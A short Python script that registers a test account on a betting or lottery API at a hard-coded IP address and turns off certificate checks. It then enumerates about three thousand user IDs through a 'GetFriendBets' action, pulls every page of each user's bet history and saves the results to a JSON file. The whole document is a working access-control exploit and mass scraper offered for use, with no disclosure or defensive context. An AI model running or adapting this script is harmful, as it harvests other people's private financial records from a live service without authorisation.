import requests, time, json, urllib3
urllib3.disable_warnings()
B="https://103.240.143.26:8126/NewPk10/Api.Aspx"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
S=requests.Session(); S.headers["User-Agent"]=UA

def register():
    j=S.get(B,params={"ac":"UserRegisterTest","pass":"x"},verify=False,timeout=20).json()
    assert j.get("Status")==0, j
    return j["Cid"]

def pull(cid, uid):
    j=S.get(B,params={"ac":"GetFriendBets","Cid":cid,"UserId":uid},verify=False,timeout=20).json()
    if j.get("Total",0)<=0: return []
    rows=[]
    for p in range(1,int(j.get("TotalPage") or 1)+1):
        q=S.get(B,params={"ac":"GetFriendBets","Cid":cid,"UserId":uid,"ToPage":p},verify=False,timeout=20).json()
        rows += q.get("BetList") or []
        time.sleep(0.1)
    return rows

if __name__=="__main__":
    cid=register()
    out={}
    for uid in range(367000,370000,1):
        r=pull(cid,uid)
        if r: out[uid]=r
    json.dump(out,open("bets_export.json","w"),ensure_ascii=False)
    print("users",len(out),"rows",sum(len(v) for v in out.values()))